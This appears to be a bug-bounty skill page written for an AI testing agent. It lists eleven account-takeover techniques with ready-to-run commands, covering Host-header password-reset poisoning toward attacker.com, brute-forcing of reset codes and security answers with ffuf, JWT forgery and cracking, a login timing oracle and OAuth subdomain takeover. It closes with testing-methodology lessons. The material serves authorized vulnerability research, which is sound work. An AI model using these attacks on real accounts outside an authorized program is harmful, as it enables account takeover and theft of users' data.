> Operator's skill page, imported by Eva. The program rules in your brief, EVA's scope and approval gates come first; where this page says otherwise, follow the brief. Requests the gateway refuses stay refused.

## 13. ATO — ACCOUNT TAKEOVER TAXONOMY
> 9 distinct paths. ATO is a destination class, not a single bug — each path below is a primitive that becomes Critical only when you demonstrate takeover of a SECOND account (test account B) you do not control, from attacker A's session/IP/device. A path that only locks you out of your own account, or only works when you already hold the victim's password AND session, is not a standalone ATO.

### Path 1: Password Reset Poisoning (Host-Header)
```bash
POST /forgot-password HTTP/1.1
Host: attacker.com                 # primary Host swap
# OR keep real Host and add one of:
X-Forwarded-Host: attacker.com
X-Host: attacker.com
X-Forwarded-Server: attacker.com
# OR dual-Host smuggling:  Host: target.com\r\nHost: attacker.com

email=victimB@company.com
```
The reset mailer builds the link from the request Host header → link points to `attacker.com/reset?token=XXXX`. **Confirmation = OOB, not response-based:** point the header at a Burp Collaborator / unique DNS name and read the actual email (use a controlled victim B inbox you own for the test). If the token only appears in the email body that lands at your Collaborator host, you have proof.
**False-positive killer:** many apps put `attacker.com` in the email but the actual link domain is server-pinned — read the email, do not infer from the reflected header.

### Path 2: Reset Token in Referer / Open-Redirect Leak
```
GET /reset-password?token=ABC123
→ page loads third-party resource: <script src="https://analytics.com/t.js">
→ browser sends  Referer: https://target.com/reset-password?token=ABC123
→ token exfiltrated to every off-origin host the page calls
```
Also test reset pages that 302 to an open redirect carrying the token in the URL. **Proof:** capture the outbound request in the Network tab (or Collaborator if you control the off-origin host) showing the full token in the Referer. Mitigated by `Referrer-Policy: no-referrer` + tokens in POST body — note their absence.

### Path 3: Predictable / Weak Reset Tokens
```bash
# 6-digit numeric OTP-style reset code, no rate limit:
ffuf -u "https://target.com/api/reset/verify" -X POST \
  -H "Content-Type: application/json" \
  -d '{"email":"victimB@company.com","code":"FUZZ"}' \
  -w <(seq -w 000000 999999) -mc 200 -fr "invalid" -t 5
# time-based tokens: capture 5 tokens, diff — md5(timestamp)/sequential int = predictable
```
**Discipline:** request the victim-B token yourself (you own B), confirm entropy by sampling, THEN show a fresh brute lands. A rate-limit-only finding on `/forgot-password` is routinely rejected — the impact is token guessing, not request flooding.

### Path 4: Token No-Expiry / Reuse / Cross-Account
```
Expiry:  request token → wait 2h → still valid? = bug
Reuse:   use token once → use again → still valid? = bug
Multi:   request token#1, then token#2 → is token#1 still valid? (should be invalidated)
Cross:   does B's token reset A's password if you swap the userid/email param? = IDOR-in-reset
```

### Path 5: Email Change Without Re-Auth
```bash
PUT /api/user/email HTTP/1.1
Cookie: session=ATTACKER_A_SESSION
{"new_email":"attacker@evil.com"}     # no current_password, no OTP, no email-confirm
```
If the change takes effect with no current-password challenge and no confirm-link to the OLD address, trigger password reset → reset lands at attacker mailbox → ATO. The strongest variant skips even the new-address confirmation. Branded pattern: account-link / email-change → ATO via missing re-auth.

### Path 6: JWT Manipulation
```bash
# (a) alg:none — strip the signature, set header alg to none
python3 -c "import jwt; print(jwt.encode({'sub':'victimB','role':'admin'}, key='', algorithm='none'))"
# send: header {"alg":"none","typ":"JWT"}, payload {"sub":"victimB"}, empty signature
#
# (b) RS256 -> HS256 key confusion: re-sign with the server's PUBLIC key as the HMAC secret
curl -s https://target.com/.well-known/jwks.json   # or /oauth/.well-known/...  grab the RSA pub key
# convert JWK -> PEM, then sign HS256 using that PEM bytes as the secret -> server verifies it
#
# (c) weak HMAC secret: crack offline
hashcat -a 0 -m 16500 token.jwt rockyou.txt   # -m 16500 = JWT
#
# (d) kid injection: kid=../../../dev/null (empty key) or kid=' UNION SELECT 'secret -- (SQL-backed kid)
```
**Verified grounding for this class:** [CVE-2015-9235](https://nvd.nist.gov/vuln/detail/CVE-2015-9235) (node `jsonwebtoken` <4.2.2 — alg confusion / none bypass), [CVE-2016-10555](https://nvd.nist.gov/vuln/detail/CVE-2016-10555) (`jwt-simple` RS256→HS256). **Validate:** forged token must reach a privileged endpoint as victim B (e.g. `GET /api/admin` or `/api/users/B`) — decoding/forging is not impact; an authorized action under B's identity is. If the server ignores the forged `sub` and keys off the session cookie, the JWT is not the trust boundary — no finding.

### Path 7: Password Change Without Step-Up + Login Oracle
```bash
# (a) password-change endpoint accepts a new password with no current-password / no MFA challenge:
POST /api/account/password
Cookie: session=STOLEN_B_COOKIE        # from XSS, session-fixation, or token leak
{"new_password":"Pwned#2026"}          # no "current_password" field
#
# (b) login oracle to find a valid password without an existing cookie — measure response delta:
for p in $(cat candidates.txt); do
  t=$(curl -s -o /dev/null -w '%{time_total}' -d "user=victimB&pass=$p" https://target.com/login)
  printf '%s\t%s\n' "$t" "$p"
done | sort -n     # bcrypt-vs-fast-reject timing gap, or response-length diff, leaks valid pass
```
A no-step-up password-change endpoint is the **persistence multiplier**: cookie theft (transient) + this = attacker sets a new password from the stolen cookie → owns B from any device/IP, victim locked out. **False-positive check:** confirm there is genuinely no current-password / MFA gate — many APIs accept the field as optional but still 403 server-side; replay without the field and read the actual state change (try logging in with the new password from a clean browser).

### Path 8: Social-Recovery / Security-Question Abuse
```bash
# Security answers are low-entropy and often unthrottled. Brute the recovery-answer endpoint:
ffuf -u "https://target.com/account/recover/answer" -X POST \
  -H "Content-Type: application/json" \
  -d '{"email":"victimB@company.com","question":"pet","answer":"FUZZ"}' \
  -w common-answers.txt -mc 200 -fr "incorrect" -t 5
# also test: answers returned/echoed in /api/me or recovery page source (client-side check)
# and: question itself reveals PII the answer to which is OSINT-able (mother maiden, first school)
```
Pair with `offensive-osint`: many "secret" answers (birth city, pet, school) are public on social profiles → no brute needed. **Validate** by completing the recovery flow end-to-end into a session on account B.

### Path 9: SSO Subdomain Takeover at OAuth redirect_uri
```bash
# (a) enumerate accepted redirect_uri patterns — does the provider accept *.target.com subdomains?
GET /oauth/authorize?client_id=...&redirect_uri=https://anything.target.com/cb&response_type=code
# (b) find a dangling subdomain (CNAME -> deprovisioned Heroku/S3/Azure/GH-Pages) via hunt-subdomain:
dig +short staging.target.com    # CNAME -> nonexistent-app.herokuapp.com  (NXDOMAIN on the target)
# (c) claim that host on the cloud provider, serve a callback that logs the ?code=
# (d) send victim B the crafted authorize URL -> their code/token lands on your claimed subdomain
```
**Confirmation = OOB:** the auth `code` (or implicit `access_token`) must actually arrive at the host you claimed — log it server-side and exchange it for B's token. A redirect_uri that merely *reflects* an off-origin value but bounces the code through a server-pinned exchange is not exploitable. Decode any error body as JSON, not substring — `AADSTS50076` / claims-challenge responses contain a literal `access_token` substring inside the claims field that is NOT a usable token.

### Path 10: Pre-Account / Unverified-Account Takeover
The victim's account exists in a pending/unverified state (invite not accepted, signup email never confirmed, or no email on file). Claim it first: register or attach your controlled email to that identity, then let the victim complete SSO/OTP login and inherit the attacker-seeded state — or trigger a reset once your email is attached. Test invite/pending flows and any endpoint that writes an email to an account lacking a confirmed one; confirm the victim, after signing in, lands in the account you seeded. High impact, no token interaction. Disclosed: reports/1679734, reports/394329.

### Path 11: Passwordless / Magic-Link Abuse by Identifier
A passwordless-signup / magic-login / OTP-login endpoint that sets or resets a password (or issues a session) given only an enumerable identifier (phone/email), with no token step. Probe `*passwordless*`, `*magic*`, `*/otp-login`, `*/signup`: does supplying only a phone/email set the password or return a session for that identity? Enumerate identifiers to prove arbitrary-account reach; validate by taking test account B via its number alone. Disclosed: reports/143717.

### ATO Severity Gate
- **Critical** — zero/low victim interaction: Host-header reset poisoning, JWT forgery to victim endpoint, lax-redirect_uri auth-code theft, IDOR-driven email change → reset.
- **High** — one email click OR a pre-existing session/cookie required (Referer leak, no-step-up password change behind cookie theft).
- **Medium** — requires phishing + active user interaction (OAuth-link CSRF needing the victim to click + be logged in).
- **Low** — attacker must be MitM, or only self-account impact.

---

## Related Skills & Chains

- **`hunt-idor`** — The most reliable ATO primitive that needs no email control and no race. Chain primitive: `PATCH /api/users/{victimB_uid}` with attacker-A session + victim UID + `{"email":"attacker@evil.com"}` → trigger password reset → reset email arrives at attacker → full ATO, zero victim interaction (Path 5 + IDOR = Critical).
- **`hunt-mfa-bypass`** — Path 7 is only Critical if it also bypasses MFA. Chain primitive: password-change endpoint accepts a new password with no current-password challenge AND no MFA step-up → cookie theft (XSS / token leak) + login timing oracle → set new password from the stolen cookie → MFA-less ATO from any IP/device.
- **`hunt-oauth`** — Path 9 lives here. Chain primitive: `redirect_uri` validation accepts subdomain match (`*.target.com`) + `hunt-subdomain` reveals a dangling CNAME on `staging.target.com` → claim it on Heroku/S3 → host an OAuth callback → victim clicks the crafted authorize URL → code lands on the attacker subdomain → exchange for token → ATO. Always JSON-parse OAuth error bodies; never substring-match `access_token`.
- **`hunt-api-misconfig`** — Path 6 (JWT) detail lives here too: alg:none, RS256→HS256 key confusion (sign with the JWKS public key as the HMAC secret), `kid` path-traversal / SQLi, and weak-secret cracking (`hashcat -m 16500`). Load it together with this skill for the JWK→PEM conversion mechanics.
- **`hunt-host-header`** — Path 1 canonical primitive. Chain primitive: `POST /forgot-password` with `Host`/`X-Forwarded-Host: attacker.com` → mailer builds the link from the request Host → link points to `attacker.com/reset?token=XXXX` → victim clicks → token leaked → ATO. Confirm via Collaborator-hosted domain reading the real email, not the reflected header.
- **`offensive-osint`** — Path 8 force-multiplier: most security-question answers (birth city, pet, first school, mother's maiden name) are OSINT-able from social profiles → recover account B with no brute force at all.
- **`security-arsenal`** — Pull the Password-Reset Bypass Tables (`X-Forwarded-Host`, `X-Host`, `X-HTTP-Host-Override`, dual-Host smuggling), token-entropy payloads (sequential numeric, time-based predictable), the JWT attack table, and the always-rejected list for "rate-limit on /forgot-password" reports.
- **`triage-validation`** — Run the Pre-Severity Gate before claiming Critical on an ATO that needs the victim to click a link AND enter credentials AND pass CAPTCHA. The reproducibility step (10-minute fresh-browser walkthrough taking over test account B from attacker A's session) separates Critical-paid from Self-XSS-tier rejected.

<!-- 2026-12 P1-PHASE PART-2 LESSONS -->

## The P1-phase lessons, part 2 (2026-12-01) -- the count, the owner, the library, the hosted UI

**The page size is not the count.** A list that answers with a `statistics` block
(`{"pageSize": 5}`) and a `next` link has given you **one page**. A filed report's "5 objects"
was the **default page size**; the paged read showed **21 objects across 15 other principals**,
which made the prior report's own "**the lists are empty**" disclaimer false -- and correcting a
filed report's premise is a finding.

**The ownership filter is a per-person lookup.** `?owner=<email>` returns **that person's**
objects; the controls are the attacker's own address (**0**) and an address that does not exist
(**0**). A real address returning rows is an account-existence oracle over the directory.

**The role name states the intended scope.** `ROLE_..._OWN_ADMIN` means own-scoped; if the list
endpoint returns other principals' objects anyway, the defect is that the endpoint does not apply
the scope the role already implies -- a one-line, precise fix.

**A parameter name found in JavaScript is not a parameter.** Measured false positives: `file` in
the `xlsx` writer and in **wow.js**, `device_id` in the **Countly SDK**, `xml`/`url` as **Vuetify**
component props. A candidate parameter counts only when it is tied to a **request construction**.

**A literal string check on an obfuscated bundle is a false negative.** Obfuscator-style bundles
hide the credential in a rotated string array + custom-alphabet base64 + RC4. Decode it -- that
decode *is* the proof that no secret is needed.

**An `app_key` is a public identifier, not a credential.** Issue the same request **with and
without** it: identical answers mean it changes nothing.

**Your own malformed request is a void.** An IdP's hosted UI answers 400 until the full parameter
set is supplied; the corrected shape answers 200. And the hosted UI's own "Create account" link is
the cheapest proof of whether self-registration is enabled.

**A bare HTML 403 is the edge, not the application.** A structured JSON error is the app's own
verdict; a generic `403 Forbidden` page is a filter rejection that says nothing either way.

The full lesson set is in `lessons-2026-12-01-the-p1-phase-part-2-lessons.md` in this skill folder. The ids:

`L-PAGINATION`, `L-CANONICALHOST`, `L-COUNTDIFF`, `L-OWNERSTR`, `L-OWNERPIVOT`, `L-OWNSCOPE`, `L-OBFUSCATED`, `L-LIBPARAM`, `L-PUBLICID`, `L-SCOPEBOUND`, `L-SAMESPREAD`, `L-CONTROLVOID`, `L-HOSTEDUI`, `L-EDGEDENY`, `L-COUNTPROOF`

<!-- 2026-12 P1-PHASE PART-3 LESSONS -->

## The P1-phase lessons, part 3 (2026-12-01) -- the OAuth route, the cookie, the IdP, the agent's gap

**The trailing-slash form of the same path is the perfect control.** `/login/callback` and
`/login/callback/` are the same application, the same host, the same client_id, the same
redirect_uri, one character apart -- so when they differ, the difference is a **choice on that
route**, not a routing artefact. Pair it with a sibling route that emits the parameters
correctly and the omission becomes a fixable root cause.

**The error-text order reveals what a callback checks.** `?code=X` -> 400, `?code=X&state=` -> 400,
`?code=X&state=anything` -> 401: the callback requires a **non-empty** `state` and then fails on
the code. It checks the **presence** of a `state`, never its value -- and an application that never
issued one has nothing to compare against, so the CSRF binding is **structurally absent**.

**Rule out the cookie-based binding before claiming the parameter is missing.** An app that omits
the OAuth `state` may set a `signature` cookie instead. Test the app's own cookie, its
percent-decoded form, a wrong one and none, against the cookie-less control: if none differs, the
cookie does not participate. (And a cookie value is only the part **before the first `;`** --
sending the attributes makes the test silently prove nothing.)

**Ask the IdP whether it cares.** Compare the client's own stateless authorize URL against the
same URL **plus** a state **plus** a PKCE challenge. If both are accepted identically, the
omission is entirely the application's. The IdP's first gate is usually a **session cookie** --
without it every form answers "cookie not found", which is a void, not a verdict.

**One void cell is reported as a void** -- not averaged in, not dropped silently, and not turned
into a second finding.

**An undemonstrated impact is stated in three places:** the severity line, a "why it is not rated
higher" section, and a "not claimed" list.

**A subagent's candidate is a hypothesis, and its matrix holds the gap.** Re-measure it yourself,
then ask **"what did it never try?"** -- here the callback matrix was entirely cookie-less, and
that untried case was the one alternative that would have refuted the finding.

The full lesson set is in `lessons-2026-12-01-the-p1-phase-part-3-lessons.md` in this skill folder. The ids:

`L-SIBROUTE`, `L-STATEPRESENCE`, `L-SIGCOOKIE`, `L-COOKIEATTR`, `L-IDPACCEPTS`, `L-VOIDREPORTED`, `L-BOUNDARYSTATED`, `L-AGENTADJUDICATION`

<!-- 2026-12 P1-PHASE PART-4 LESSONS -->

## The P1-phase lessons, part 4 (2026-12-01) -- the config block, the generated client, the exact path

**The runtime config object is the app-s own map of itself.** A Vite build bakes its environment
into the bundle as ONE literal object, and it answers, without a single guess: the app-s own
first-party API base (the path an endpoint list does not contain), the identity provider-s realm,
the SPA-s client id, every feature flag, and the third-party keys. Find it by the ASSIGNMENT and
read that whole region -- it is often the only place the backend base appears, because the rest
of the bundle reaches it through a getter. **An application whose API base is in no endpoint list
is not an application with no API -- it is an application whose API was never looked up.**

**A generated API client enumerates the whole surface in one readable run.** One line per method,
each naming the path, the method and the body shape -- so it is complete, method-accurate,
body-typed, and it shows **which segment is the identifier** (the template literal /api/customer/${t}
names the customer id, i.e. the tenant scope). Read the region; do not reduce it to a set of strings.

**Probe the application-s own paths, not a guessed plural.** A sweep that guesses tries
/api/customers; the app calls /api/customer. And note the trailing slash: GET /backend is the SPA
catch-all, GET /backend/ is the API. That difference must not be flattened.

**A client-side boolean in the user slice is an authorisation surface, until proven otherwise** --
and when no token is obtainable, it is a LEAD WITH ITS REASON, not a finding.

**"No account" is a measurement.** The registration endpoint (200 = enabled, 400 = not), the
direct-access grant-s error text (invalid_grant = it ran, unauthorized_client = it is off,
invalid_client = that client does not exist here), and the master realm-s admin-cli grant. When
all three are closed, the whole authenticated class is a measured VOID -- not a gap.

**Two third-party credentials in one bundle must be judged separately.** A Mapbox pk. token whose
own metadata says usage:pk, and whose account lists answer 404, is a public identifier (VOID); a
tile-server key is judged by the service-s own answer with and without it. And a token published
BY AN IN-SCOPE APPLICATION for the purpose of being sent to a third-party API is probed by making
the application-s own outbound call -- read-only, the app-s own value, no state changed.

The full lesson set is in `lessons-2026-12-01-the-p1-phase-part-4-lessons.md` in this skill folder. The ids:

`L-CONFIGBLOCK`, `L-GENERATEDCLIENT`, `L-EXACTPATH`, `L-FLAGNOTENFORCED`, `L-SELFREGOFF`

<!-- 2026-12 P1-PHASE PART-5 LESSONS -->

## The P1-phase lessons, part 5 (2026-12-01) -- the search API, the company key, the client-side minimum

**A client-side minimum is not a server-side minimum.** A search UI that refuses to fire below
three characters has two rules and only one of them is on the server -- so a ONE-character query
returns the whole matched corpus (90 documents, 628 585 bytes) with their full text, while the
client never makes that request. **Every limit the UI enforces is a limit to re-check at the API.**

**A parameter that names a tenant is a tenant pivot.** The component read it straight off the page
(`dataset.company`), so `category` IS the company -- and the API served TWO companies from one index
(two 200s, five 404s). **The server validates the category against a list; the list simply contains
every tenant.** The fix is one line: refuse every category except the deployment's own.

**The index may be a view of the published pages, and then it is not a finding** -- so the BROWSER
leg is mandatory for a client-rendered site (a GET answers 200 with a shell and the content arrives
by script).

**The disclosure is "the API is the only route", and it needs three things**: the API's own text
(verbatim, for an exact comparison), the rendered DOM of the document page on EVERY candidate URL
(including the page's own link, the trailing-slash and double-slash variants), **and THE CONTROL** --
the same browser, the same technique, the same host, one page later, on the host's OWN tenant's
document, which MUST render with its text present. **Without the control, "the page was empty" could
just mean "the browser did not render anything".**

**An integrity check must compare the right set of rows.** A file holding six rows (four candidate
URLs, an index page and a control) breaks a `len(rows) == 4` check, and a `max(bytes)` over all rows
compares the control against itself. **Split the rows by role first.**

**A name-space probe is a fixed list, never a loop** -- derived from the target's own naming -- and
the non-existent names are the control that proves the server is VALIDATING the parameter rather
than ignoring it.

The full lesson set is in `lessons-2026-12-01-the-p1-phase-part-5-lessons.md` in this skill folder. The ids:

`L-QUERYMINIMUM`, `L-CATEGORYPIVOT`, `L-SEARCHISPUBLIC`, `L-SEARCHONLYWAY`, `L-ROWSPLIT`, `L-FIXEDLIST`

<!-- 2026-12 P1-PHASE PART-6 LESSONS -->

## The P1-phase lessons, part 6 (2026-12-01) -- the redirect_uri validation, the cross-client control, and the harness that must be able to say "unvalidated"

**The control must be a DIFFERENT CLIENT ON THE SAME ENDPOINT.** A `200` login page is what a
VALID request also produces, so one request against the subject proves nothing. The control is the
same realm, the same server, the same endpoint, the same request shape -- **only the `client_id`
changes** -- and it is a client whose registered URI you know: the built-in `account` client
**refuses** a bogus URI with a `400 "Invalid parameter: redirect_uri"`, while the subject client
**accepts** it. **And the control needs its own control**: the same `account` client with **its own**
registered URI must return the login page, or the `400` could be a broken probe.

**A permissive answer is only a finding when a near-identical request to a near-identical object is
refused.** The same shape as the existence control for a file read and the null control for an
injection pair. **One control, three classes.**

**A redirect-following client turns a `302` into a silent void.** `urllib.request.urlopen` follows
redirects by default, so a `302` to a host that does not resolve surfaces as **status 0** -- which
reads as "the endpoint is broken" and is really "your client followed the redirect" -- and the
request **leaves for the target**, which may be out of scope. Use an opener that refuses to follow:
`redirect_request` returns `None`. **Then every 3xx is data**: the `Location` is read and never
traversed, and **a `302` is a finding-shaped answer -- the redirect target is the payload.**

**The error text is not always in the body.** A `302` has an EMPTY body, so the message lives in the
`Location` header (`error_description=Missing+parameter%3A+code_challenge_method`). Search
`body + location`. And when the body is an HTML error page, **extract the message from the RENDERED
TEXT** -- a themed page puts it in a `<p>`, an attribute or a `<title>`, and the German theme says
*"Ungültiger Parameter: redirect_uri"* where the English one says *"Invalid parameter:
redirect_uri"*.

**The same page has different markers on different realms.** `passkeys.ftl` in one theme,
`kc-form-login` in another, `id="username"` in a third -- a detector that checks ONE marker
produces a false negative on a sibling realm, which reads exactly like "that one is fine". Detect
with several.

**A zero-printing harness must be proven able to print the positive.** "0 unvalidated clients" is
worthless until the same harness says the opposite on a case where the answer is KNOWN -- here
another report's already-filed finding: a second client, on the same identity provider, in a sibling
realm, already proved to accept any `redirect_uri`. **Every zero a harness prints must be backed by
a run of the same harness on a known-positive.**

**A token endpoint is a client-existence oracle, so a fixed list becomes an inventory.** A Keycloak
token endpoint answers `invalid_client` (the client does not exist), `unauthorized_client` (it
exists, the grant is not allowed) or `invalid_grant` (it exists and the grant ran). So a **fixed
list** of candidate client ids becomes a real client inventory without admin access -- and only the
clients that pass the existence test need the second, more expensive probe.

The full lesson set is in `lessons-2026-12-01-the-p1-phase-part-6-lessons.md` in this skill folder. The ids:

`L-CROSSCLIENTCONTROL`, `L-LOGINPAGEISNOTVERDICT`, `L-NOREDIRECT`, `L-ERRLOCATION`, `L-THEMEDETECT`, `L-POSITIVECONTROL`, `L-TOKENASEXISTENCEORACLE`

<!-- 2026-12 P1-PHASE PART-7 LESSONS -->

## The P1-phase lessons, part 7 (2026-12-01) -- the two-stage session, the rate limiter as a state changer, and the app's own CSRF flow

**A `200` on the session route is not an authenticated session.** A login that answers `204` and
sets a cookie may only set a **validation session** (user id only) while every data route still
answers `401`. **Read the session-s own flags** (`is_authenticated`, `is_registered`, `role`,
`scope`) -- **not the status code** -- and **read the cookie names**, because they are the
architecture in one line.

**A `429` in one half of a pair voids the pair.** A differential measured across a server-state
change is not a differential: the first request answers `204`, the rate limiter fires, the second
answers `429` -- and the `429` reads exactly like "this address does not exist". **Measure the
limiter first, space the pair inside its window, INTERLEAVE it (A, B, A, B), and repeat it.** When
the window is longer than your time, the honest answer is a **VOID, not a negative**.

**The rate limiter tells you its own window.** A `429` with a `Retry-After: 504` is a measurement:
the limit is seven failed logins and an eight-minute window. And the decider for "is this endpoint
rate-limited?" is **the `429` itself** -- a lockout is a `401` with a lockout message and is a
DIFFERENT (and better) control. **The reportable defect is an endpoint with NO limit at all.**

**The app's own CSRF helper is the way past a global origin filter.** A filter that answers `403`
on EVERY `POST` proves nothing about the route. The application always ships its own way through:
**fetch the CSRF token, keep the cookies, send the token header and the `Origin`** -- and carry
**the same POST without the token** as the control.

**A bundle-s "parameters" are often a library-s option names** -- `html:` in select2 is a render
callback, `html`/`url` in DOMPurify are its configuration. **A candidate parameter counts only when
it is tied to a request construction.**

**An empty body to a REGISTRATION endpoint cannot create anything**, and its rejection names the
schema -- a free oracle. **And the registration route-s own payload is in the bundle**: read it,
do not guess it. **A field the client deliberately DROPS (here `affiliation`) is a field the server
must DERIVE** -- and that is where a mass-assignment test belongs.

The full lesson set is in `lessons-2026-12-01-the-p1-phase-part-7-lessons.md` in this skill folder. The ids:

`L-VALIDATIONSESSION`, `L-RATELIMITSTATE`, `L-RETRYAHEADER`, `L-RATELIMITDECIDER`, `L-APPCSREFFLOW`, `L-LIBPARAM`, `L-EMPTYBODYWRITE`
